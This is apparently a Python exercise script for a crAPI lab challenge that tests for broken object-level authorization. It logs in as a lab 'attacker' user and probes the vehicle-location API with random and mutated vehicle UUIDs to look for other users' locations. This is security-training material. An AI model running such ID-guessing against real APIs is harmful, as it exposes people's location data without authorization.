#!/usr/bin/env python3
"""Challenge 16: BOLA attempt on vehicle location (unsuccessful - wrong ID guesses)"""
import argparse, sys, time, random, uuid
from pathlib import Path
from typing import Optional, List, Dict, Any, Tuple
import requests, yaml

def load_config(path: str) -> dict:
    with open(path, "r") as f:
        return yaml.safe_load(f)

def login(base_url: str, email: str, password: str, timeout: float = 15) -> Optional[str]:
    url = f"{base_url.rstrip('/')}/identity/api/auth/login"
    try:
        r = requests.post(url, json={"email": email, "password": password}, timeout=timeout)
        r.raise_for_status()
        data = r.json()
        return data.get("token") or data.get("access_token")
    except:
        return None

def get_own_vehicles(base_url: str, token: str, timeout: float = 15) -> List[Dict[str, Any]]:
    url = f"{base_url.rstrip('/')}/identity/api/v2/vehicle/vehicles"
    headers = {"Authorization": f"Bearer {token}"}
    try:
        r = requests.get(url, headers=headers, timeout=timeout).json()
        return r if isinstance(r, list) else r.get("vehicles") or []
    except:
        return []

def get_vehicle_location(base_url: str, token: str, vehicle_id: str, timeout: float = 15) -> Tuple[int, Optional[Dict[str, Any]]]:
    url = f"{base_url.rstrip('/')}/identity/api/v2/vehicle/{vehicle_id}/location"
    headers = {"Authorization": f"Bearer {token}"}
    try:
        r = requests.get(url, headers=headers, timeout=timeout)
        try:
            body = r.json()
        except:
            body = None
        return r.status_code, body
    except:
        return 0, None

def mutate_uuid(v: str) -> str:
    chars = list(v)
    for _ in range(random.randint(3, 6)):
        i = random.randrange(len(chars))
        if chars[i] in "0123456789abcdef":
            chars[i] = random.choice("0123456789abcdef")
    return "".join(chars)

def main():
    parser = argparse.ArgumentParser(description="Challenge 16: BOLA attempt on Vehicle Location (unsuccessful)")
    parser.add_argument("--config", default="../crapi_config.yaml")
    parser.add_argument("--attacker-email", default="mike1@my.lab")
    parser.add_argument("--count", type=int, default=10, help="Number of random vehicle ID guesses")
    args = parser.parse_args()

    cfg = load_config(Path(args.config))
    base_url = cfg["target"]["base_url"]
    password = cfg["known_users"]["password"]

    print(f"[*] Challenge 16: BOLA attempt on Vehicle Location (unsuccessful)\n[*] Target: {base_url}\n" + "-"*60)

    token = login(base_url, args.attacker_email, password)
    if not token:
        print("[!] Login failed"); sys.exit(1)
    print("[+] Logged in")
    time.sleep(0.5)

    vehicles = get_own_vehicles(base_url, token)
    own_vehicle_id = vehicles[0].get("uuid") if vehicles else None
    if own_vehicle_id:
        status, body = get_vehicle_location(base_url, token, own_vehicle_id)
        print(f"[+] Sanity check: own vehicle {own_vehicle_id} -> HTTP {status} "
              f"({'accessible' if status == 200 else 'not accessible'})")
        time.sleep(0.5)
    else:
        print("[!] No own vehicles found; will use random UUID guesses only")

    guesses: List[str] = [str(uuid.uuid4()) for _ in range(args.count)]
    if own_vehicle_id:
        guesses.extend(mutate_uuid(own_vehicle_id) for _ in range(min(5, args.count)))
    random.shuffle(guesses)

    print(f"\n[!] BOLA ATTEMPT: probing vehicle location with {len(guesses)} guessed vehicle IDs...")
    print("-"*60)

    success = 0
    results: Dict[int, int] = {}
    for i, vid in enumerate(guesses, 1):
        status, body = get_vehicle_location(base_url, token, vid)
        results[status] = results.get(status, 0) + 1
        if status == 200 and body and body.get("vehicleLocation"):
            success += 1
            vl = body.get("vehicleLocation", {})
            print(f"[+] Guess {i}/{len(guesses)} {vid} -> HTTP 200 UNAUTHORIZED ACCESS lat={vl.get('latitude')}")
        else:
            msg = (body or {}).get("message", "") if isinstance(body, dict) else ""
            print(f"[.] Guess {i}/{len(guesses)} {vid} -> HTTP {status} {msg}")
        time.sleep(0.3)

    print("-"*60)
    print(f"[*] Attempts: {len(guesses)} | Responses: {results}")
    if success:
        print(f"[+] WARNING: {success} guessed IDs resolved to real vehicles (BOLA vulnerable)")
    else:
        print("[!] BOLA ATTEMPT UNSUCCESSFUL: no guessed ID matched a real vehicle")
        print("[!] No other user's vehicle location was accessed")

if __name__ == "__main__":
    main()
